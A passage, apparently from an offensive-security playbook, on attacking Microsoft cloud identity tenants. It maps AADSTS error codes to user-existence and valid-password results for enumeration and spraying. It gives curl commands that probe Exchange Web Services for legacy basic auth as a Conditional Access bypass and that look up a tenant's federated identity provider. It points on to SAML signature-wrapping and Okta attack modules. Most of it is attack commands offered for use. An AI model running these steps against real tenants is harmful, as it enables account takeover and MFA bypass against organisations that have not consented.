# AADSTS50034 = user absent; AADSTS50126 = user exists, wrong pw; AADSTS50076 = user+pw valid, MFA blocks
# ⚠ TRAP: response body may contain literal "access_token" substring even on failure — parse "error" field, NOT presence of "access_token"
```

**Legacy-protocol surface (Conditional Access bypass candidates):**
```bash
# EWS and ActiveSync often excluded from CA policies — test separately
curl -skI "https://outlook.office365.com/EWS/Exchange.asmx" -u "user@example.com:SENTINEL" | grep -i "www-authenticate\|x-ms-diagnostics"
# BasicAuth response = legacy auth enabled; pivot to hunt-mfa-bypass for CA-bypass chain
```

**Federated tenant chain (Managed → ROPC is primary; Federated → follow AuthURL):**
```bash
# If NameSpaceType=Federated, get the IdP
AUTHURL=$(curl -sk "https://login.microsoftonline.com/getuserrealm.srf?login=probe@TARGET_DOMAIN&xml=1" | grep -oE '<AuthURL>[^<]+' | sed 's/<AuthURL>//')
echo "IdP: $AUTHURL"
# ADFS → hunt-saml for XSW; Okta → okta-attack; Ping → saml SP probe
```
